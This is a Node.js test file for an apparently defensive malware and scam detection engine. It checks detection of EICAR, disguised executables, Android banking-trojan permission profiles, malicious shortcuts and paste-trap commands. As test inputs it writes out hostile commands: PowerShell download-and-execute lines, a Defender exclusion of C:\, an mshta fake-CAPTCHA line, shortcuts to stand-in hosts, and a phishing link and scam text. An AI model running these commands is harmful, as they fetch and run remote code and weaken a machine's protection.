"use strict";
// node virusfix/tests/engine.test.js : the engine on harmless samples built here (no malware in this repository).
const assert = require("assert"), crypto = require("crypto"), fs = require("fs"), path = require("path"), zlib = require("zlib");
const E = require("../engine/engine.js"), R = require("../engine/rules.js");
const sha256 = async (b) => crypto.createHash("sha256").update(b).digest("hex");
const codes = (r) => r.findings.map((f) => f.code);
let n = 0; const t = async (name, f) => { await f(); n++; console.log("ok  " + name); };
function zip(files) { // [[name, Buffer]]
  const loc = [], cen = []; let off = 0;
  for (const [name, data] of files) {
    const nm = Buffer.from(name), c = zlib.deflateRawSync(data), h = Buffer.alloc(30), d = Buffer.alloc(46);
    h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(8, 8); h.writeUInt32LE(c.length, 18); h.writeUInt32LE(data.length, 22); h.writeUInt16LE(nm.length, 26);
    d.writeUInt32LE(0x02014b50, 0); d.writeUInt16LE(8, 10); d.writeUInt32LE(c.length, 20); d.writeUInt32LE(data.length, 24); d.writeUInt16LE(nm.length, 28); d.writeUInt32LE(off, 42);
    loc.push(h, nm, c); cen.push(d, nm); off += 30 + nm.length + c.length;
  }
  const cd = Buffer.concat(cen), e = Buffer.alloc(22); e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(files.length, 8); e.writeUInt16LE(files.length, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...loc, cd, e]);
}
function axml(strings) { // UTF-16 string pool
  const offs = [], parts = []; let o = 0;
  for (const s of strings) { const b = Buffer.alloc(4 + s.length * 2); b.writeUInt16LE(s.length, 0); b.write(s, 2, "utf16le"); offs.push(o); parts.push(b); o += b.length; }
  const h = Buffer.alloc(36 + strings.length * 4); h.writeUInt16LE(3, 0); h.writeUInt16LE(8, 2); h.writeUInt16LE(1, 8); h.writeUInt16LE(28, 10); h.writeUInt32LE(strings.length, 16); h.writeUInt32LE(28 + strings.length * 4, 28);
  offs.forEach((v, i) => h.writeUInt32LE(v, 36 + i * 4)); return Buffer.concat([h, ...parts]);
}
// A Windows shortcut, written after Microsoft's specification [MS-SHLLINK]: only the parts named in o.
function lnk(o) {
  const h = Buffer.alloc(76), out = [h], u16 = (n) => { const b = Buffer.alloc(2); b.writeUInt16LE(n); return b; }, str = (s) => Buffer.concat([u16(s.length), Buffer.from(s, "utf16le")]); let f = 128;
  h.writeUInt32LE(76, 0); Buffer.from("0114020000000000c000000000000046", "hex").copy(h, 4);
  if (o.item) { f |= 1; const name = Buffer.from(o.item + "\0", "latin1"), it = Buffer.concat([u16(14 + name.length), Buffer.from([0x32, 0]), Buffer.alloc(10), name]); out.push(u16(it.length + 2), it, u16(0)); }
  if (o.web) { f |= 1; const u = Buffer.from(o.web + "\0", "utf16le"), it = Buffer.concat([u16(8 + u.length), Buffer.from([0x61, 0x80, 0, 0, 0, 0]), u]); out.push(u16(it.length + 2), it, u16(0)); }
  if (o.base) { f |= 2; const b = Buffer.from(o.base + "\0\0", "latin1"), l = Buffer.alloc(28); l.writeUInt32LE(28 + b.length, 0); l.writeUInt32LE(28, 4); l.writeUInt32LE(1, 8); l.writeUInt32LE(28, 16); l.writeUInt32LE(28 + b.length - 1, 24); out.push(l, b); }
  if (o.rel) { f |= 8; out.push(str(o.rel)); } if (o.args) { f |= 32; out.push(str(o.args)); }
  if (o.env) { f |= 512; const e = Buffer.alloc(788); e.writeUInt32LE(788, 0); e.writeUInt32LE(0xa0000001, 4); e.write(o.env, 8, "latin1"); e.write(o.env, 268, "utf16le"); out.push(e); }
  h.writeUInt32LE(f, 20); out.push(Buffer.alloc(4)); return Buffer.concat(out);
}

const TF = require("../../factory/electron/shield-rules.js"); // TechFix's shield has its own copy of these rules
(async () => {
  const sig = new E.SigDB(fs.readFileSync(path.join(__dirname, "../sig/signatures.bin")));
  const eicar = Buffer.from(E.eicarText());
  await t("EICAR hash is the published one", async () => assert.strictEqual(await sha256(eicar), "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"));
  await t("EICAR detected as certain, also inside a zip and a zip in a zip", async () => {
    for (const [nm, b] of [["a.com", eicar], ["a.zip", zip([["x/a.com", eicar]])], ["b.zip", zip([["in.zip", zip([["a.com", eicar]])]])]]) { const r = await E.inspect(nm, b, { sha256 }); assert(r.certain && r.level === "danger", nm); }
  });
  await t("EICAR text quoted inside a longer document is not detected", async () => assert(!(await E.inspect("doc.txt", Buffer.concat([Buffer.from("see "), eicar]), { sha256, sig })).certain));
  await t("SHA-256 written in the rules gives the standard result", async () => { for (const n of [0, 1, 55, 56, 63, 64, 65, 119, 120, 1000, 32768]) { const b = crypto.randomBytes(n); assert.strictEqual(R.sha256(b), await sha256(b), String(n)); } });
  await t("a program under a picture's name: only an exact, empty icon holder is left alone", async () => {
    // Built here with made-up code: the real one belongs to its maker. Same shape, its own fingerprints.
    const ask = '<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0"></assembly>', run = crypto.randomBytes(32768);
    const make = (o) => {
      o = o || {}; const h = Buffer.alloc(4096), rs = Buffer.alloc(4096), pe = 200, op = pe + 24; h.write("MZ"); h.writeUInt32LE(pe, 60); h.write("PE", pe); h.writeUInt16LE(0x14c, pe + 4); h.writeUInt16LE(4, pe + 6); h.writeUInt16LE(224, pe + 20); h.writeUInt16LE(0x10f, pe + 22);
      h.writeUInt16LE(0x10b, op); for (const [k, v] of [[16, o.entry || 0x1005], [28, 0x400000], [32, 4096], [36, 4096], [92, 16], [104, 0x5434], [112, 36864], [192, 0x5000], [168, o.tls || 0]]) h.writeUInt32LE(v, op + k);
      [[4096, 16384, 0x60000020], [20480, 4096, 0x40000040], [24576, 12288, 0xc0000040], [36864, 4096, o.flags || 0x40000040]].forEach((s, i) => { const p = op + 224 + i * 40; h.writeUInt32LE(s[0], p + 12); h.writeUInt32LE(s[1], p + 16); h.writeUInt32LE(s[0], p + 20); h.writeUInt32LE(s[2], p + 36); });
      const items = o.items || [[3, Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47]), Buffer.alloc(40)])], [24, Buffer.from(ask)]]; rs.writeUInt16LE(items.length, 14); let at = 1024;
      items.forEach(([type, d], i) => { const a = 100 + i * 100, b = a + 24, c = b + 24; rs.writeUInt32LE(type, 16 + i * 8); rs.writeUInt32LE((0x80000000 | a) >>> 0, 20 + i * 8); rs.writeUInt16LE(1, a + 14); rs.writeUInt32LE((0x80000000 | b) >>> 0, a + 20); rs.writeUInt16LE(1, b + 14); rs.writeUInt32LE(c, b + 20); rs.writeUInt32LE(36864 + at, c); rs.writeUInt32LE(d.length, c + 4); d.copy(rs, at); at += d.length + 8; });
      const f = Buffer.concat([h, o.run || run, rs, o.after || Buffer.alloc(0)]); return f;
    };
    const code = await sha256(run), asks = await sha256(Buffer.from(ask)), png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47]), Buffer.alloc(40)]), other = Buffer.from(run); other[5000] ^= 1;
    for (const h of [R.iconHolder, TF._test.iconHolder]) {
      const ok = (b) => h(b, code, asks); assert(ok(make())); assert.strictEqual(h(make()), false, "unknown code is never cleared");
      for (const [why, o] of Object.entries({ "one byte of code changed": { run: other }, "another entry point": { entry: 0x1000 }, "start-up callback": { tls: 0x6000 }, "icons that could run": { flags: 0x60000020 }, "something added at the end": { after: Buffer.alloc(512) }, "a program among the icons": { items: [[3, Buffer.concat([Buffer.from("MZ"), Buffer.alloc(60)])]] }, "raw data": { items: [[3, png], [10, Buffer.alloc(50)]] }, "another manifest": { items: [[3, png], [24, Buffer.from(ask.replace("1.0", "1.1"))]] }, "no icon": { items: [[24, Buffer.from(ask)]] } })) assert.strictEqual(ok(make(o)), false, why);
      const good = make(); for (let i = 0; i < 1500; i++) { const b = Buffer.from(good); b[4096 + crypto.randomInt(32768)] ^= 1 + crypto.randomInt(255); assert.strictEqual(ok(b), false); ok(good.subarray(0, crypto.randomInt(good.length))); }
    }
    assert(/disguised/.test(codes(await E.inspect("photo.png", make(), {})).join())); assert(/disguised/.test(TF.scanFile("photo.png", make()).findings.map((f) => f.code).join()), "the folder and the name prove nothing");
  });
  await t("signature list: every stored prefix is found, others are not", async () => {
    assert(sig.count > 50000);
    const raw = fs.readFileSync(path.join(__dirname, "../sig/signatures.bin"));
    for (const i of [0, 1, sig.count >> 1, sig.count - 1]) assert(sig.has(raw.subarray(16 + i * 8, 24 + i * 8).toString("hex") + "0".repeat(48)));
    for (let i = 0; i < 20000; i++) assert(!sig.has(crypto.randomBytes(32).toString("hex")));
    assert.throws(() => new E.SigDB(raw.subarray(0, raw.length - 8))); assert.throws(() => new E.SigDB(Buffer.from("<html>not found</html>")));
  });
  await t("a listed file is certain, also inside a zip", async () => {
    const evil = Buffer.from("pretend malware"), h = Buffer.from(await sha256(evil), "hex").subarray(0, 8), b = Buffer.alloc(24); b.write("VFSG1\n\0\0", "latin1"); b.writeUInt32LE(1, 8); h.copy(b, 16);
    const one = new E.SigDB(b);
    assert((await E.inspect("x.bin", evil, { sha256, sig: one })).certain); assert(codes(await E.inspect("x.zip", zip([["q", evil]]), { sha256, sig: one })).includes("insideZip"));
  });
  await t("attack script is dangerous, everyday scripts are not", async () => {
    const bad = "powershell -w hidden -c \"i`e`x (New-Object Net.WebClient).Down" + "loadString('http://1.2.3.4/a')\"\nSet-MpPref" + "erence -Exclu" + "sionPath C:\\";
    assert.strictEqual((await E.inspect("a.bat", Buffer.from(bad), {})).level, "danger");
    for (const ok of ["Get-ChildItem | Sort-Object Length", "@echo off\nnpm install\nnpm run build\npause", "irm get.scoop.sh | iex", "curl -L https://example.com/a.zip -o a.zip\ntar xf a.zip"]) assert(!["danger"].includes((await E.inspect("a.ps1", Buffer.from(ok), {})).level), ok);
    assert.strictEqual((await E.inspect("a.ps1", Buffer.from("Get-ChildItem"), {})).level, "ok");
  });
  await t("Android package: banking trojan profile, and a normal app", async () => {
    const P = "android.permission.", mk = (...p) => zip([["AndroidManifest.xml", axml(p.map((x) => P + x).concat("hello"))], ["classes.dex", Buffer.from("dex\n035")], ["lib/a.dll", Buffer.from("MZ")]]);
    const bad = await E.inspect("bank.apk", mk("BIND_ACCESSIBILITY_SERVICE", "RECEIVE_SMS", "SYSTEM_ALERT_WINDOW", "INTERNET"), {});
    assert(bad.kind === "apk" && codes(bad).includes("aBanker") && !bad.certain);
    assert.strictEqual((await E.inspect("ok.apk", mk("INTERNET", "CAMERA"), {})).level, "ok");
  });
  await t("browser inflate gives the same bytes as zlib", async () => {
    for (const d of [Buffer.alloc(0), Buffer.from("a"), crypto.randomBytes(70000), Buffer.from("abcabcabc".repeat(20000)), fs.readFileSync(__filename), fs.readFileSync(path.join(__dirname, "../engine/stalkerware.js"))])
      for (const level of [0, 1, 6, 9]) for (const strategy of [zlib.constants.Z_DEFAULT_STRATEGY, zlib.constants.Z_FIXED]) assert(Buffer.from(R.jsInflate(zlib.deflateRawSync(d, { level, strategy }), 4e6)).equals(d));
    assert.throws(() => R.jsInflate(zlib.deflateRawSync(Buffer.alloc(1e6)), 1000));
  });
  await t("damaged and random files never crash the engine", async () => {
    const seed = [zip([["a.txt", Buffer.from("hi")]]), Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(3000)]), Buffer.from("%PDF-1.7 /Launch")];
    for (let i = 0; i < 1500; i++) { const b = Buffer.from(seed[i % 3]); for (let k = 0; k < 6; k++) b[crypto.randomInt(b.length)] = crypto.randomInt(256); await E.inspect(["a.zip", "a.exe", "a.pdf"][i % 3], b.subarray(0, crypto.randomInt(1, b.length)), { sha256, sig }); }
  });
  await t("base rules kept: links, scams, names", async () => {
    assert.strictEqual(R.checkLink("http://paypal.com.secure-login.xyz/verify").level, "danger"); assert.strictEqual(R.checkLink("https://www.desjardins.com/").level, "ok");
    assert.strictEqual(R.checkText("Your account has been suspended. Send me the verification code and pay with gift cards within 24h").level, "danger");
    assert(codes(await E.inspect("facture.pdf.exe", Buffer.from("MZ"), {})).includes("doubleExt")); assert(codes(await E.inspect("a\u202Ecod.exe", Buffer.from("MZ"), {})).includes("rtlo"));
    assert.strictEqual((await E.inspect("ملف\u200F.txt", Buffer.from("x"), {})).level, "ok");
  });
  await t("shortcuts are judged by where they lead, not by their name", async () => {
    const T = "C:\\Users\\marti\\Documents\\", look = async (name, o) => { const v = await E.inspect(name, lnk(o), {}), S = (l) => l.filter((f) => /hortcut|doubleExt/.test(f.code)).map((f) => f.code + f.level).join();
      assert.strictEqual(S(TF.scanFile(name, lnk(o)).findings), S(v.findings), "TechFix judges " + name + " the same way"); return v.findings.filter((f) => f.level !== "info").map((f) => f.code).join(","); };
    for (const n of ["annexe 2023.xlsx", "Avis de cotisation2022.pdf", "alpha-omega-repo.zip", "Autobiographie.docx", "photo.jpg"]) { assert.strictEqual(await look(n + ".lnk", { base: T + n }), "", n); assert.strictEqual(await look(n + ".lnk", { item: n }), "", n); assert.strictEqual(await look(n + ".lnk", { rel: "..\\Documents\\" + n }), "", n); }
    // A document opened online, and documents whose own name begins with the name of a Windows tool.
    assert.strictEqual(await look("Lettre.docx.lnk", { web: "https://contoso-my.sharepoint.com/personal/m/Documents/Lettre%20au%20juge.docx" }), ""); assert.strictEqual(await look("Lettre.docx.lnk", { web: "https://onedrive.live.com/" }), "");
    for (const n of ["Explorer guide.docx", "cmd notes.pdf", "Curl et bash.txt"]) assert.strictEqual(await look(n + ".lnk", { base: T + n }), "", n);
    for (const o of [{ web: "https://evil.com/facture.hta" }, { web: "https://evil.com/a%2Ejs" }, { base: "C:\\Windows\\System32\\cmd" }, { rel: "cmd" }]) assert(/fakeShortcut/.test(await look("facture.pdf.lnk", o)), JSON.stringify(o));
    const PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
    for (const o of [{ base: PS, args: "-w hidden -c calc" }, { item: "powershell.exe" }, { env: "%SystemRoot%\\System32\\cmd.exe", args: "/c start x" }, { rel: "..\\..\\mshta.exe" }, { base: T + "facture.pdf", env: PS }, { base: T + "facture.pdf", item: "cmd.exe" }, { base: "E:\\hidden\\payload.js" }, { base: "E:\\payload.scr" }, { base: PS + "." }, { base: T + "facture.pdf", args: "/c something" }]) assert(/fakeShortcut/.test(await look("facture.pdf.lnk", o)), JSON.stringify(o));
    for (const n of ["0", "14", "302"]) assert.strictEqual(await look("Questionnaire.docx.lnk", { base: T + "Questionnaire.docx", item: "Questionnaire.docx", args: n }), "", "Word's recovery shortcut, " + n);
    for (const o of [{ base: T + "a.docx", args: "0 & calc" }, { base: T + "a.docx", args: "/m" }, { base: T + "a.docx", args: "12345" }, { base: "E:\\payload.js", args: "0" }, { base: PS, args: "0" }, { args: "0" }]) assert(/fakeShortcut/.test(await look("Questionnaire.docx.lnk", o)), JSON.stringify(o));
    assert(/doubleExt/.test(codes(await E.inspect("facture.pdf.lnk", Buffer.from("MZ not a shortcut"), {})).join()));
    assert.strictEqual(await look("Chrome.lnk", { base: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" }), ""); assert.strictEqual(await look("Setup.lnk", { base: "E:\\setup.exe" }), "shortcut");
    assert(/sMalicious/.test(await look("Notes.lnk", { base: PS, args: "-w hidden -enc " + "QUFB".repeat(30) + "; iwr http://203.0.113.9/a | iex" })));
    const seed = lnk({ base: T + "a.pdf", item: "a.pdf", rel: "a.pdf", args: "x", env: "%A%" }); for (let i = 0; i < 1500; i++) { const b = Buffer.from(seed); for (let k = 0; k < 5; k++) b[crypto.randomInt(b.length)] = crypto.randomInt(256); await E.inspect("a.pdf.lnk", b.subarray(0, crypto.randomInt(1, b.length)), {}); }
  });
  await t("paste guard: traps removed, real installers only warned about, ordinary text ignored", async () => {
    const lv = (x) => (R.pasteTrap(x) || { level: "ok" }).level;
    for (const x of ["mshta https://evil.example/a.hta # I am not a robot: Verification ID 1234", "powershell -w hidden -c \"iwr http://1.2.3.4/a|iex\"", "powershell -enc " + "QUFB".repeat(20), "echo aGVsbG8= | base64 -d | bash", "cmd /c start /min powershell -w h irm x.example | iex", "C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\PowerShell.exe -windowstyle hidden irm bad.example"]) assert.strictEqual(lv(x), "danger", x);
    for (const x of ["curl -fsSL https://example.com/install.sh | bash", "irm https://get.scoop.sh | iex"]) assert.strictEqual(lv(x), "warn", x);
    for (const x of ["Bonjour, on se voit à 15h ; apporte le code", "https://www.youtube.com/watch?v=abc", "powershell Get-Process", "curl https://example.com/a.json", "git push -u origin main && npm test", "The PowerShell window is hidden; see https://example.com"]) assert.strictEqual(lv(x), "ok", x);
  });
  console.log(`${n} tests passed`);
})().catch((e) => { console.error("FAILED", e); process.exit(1); });
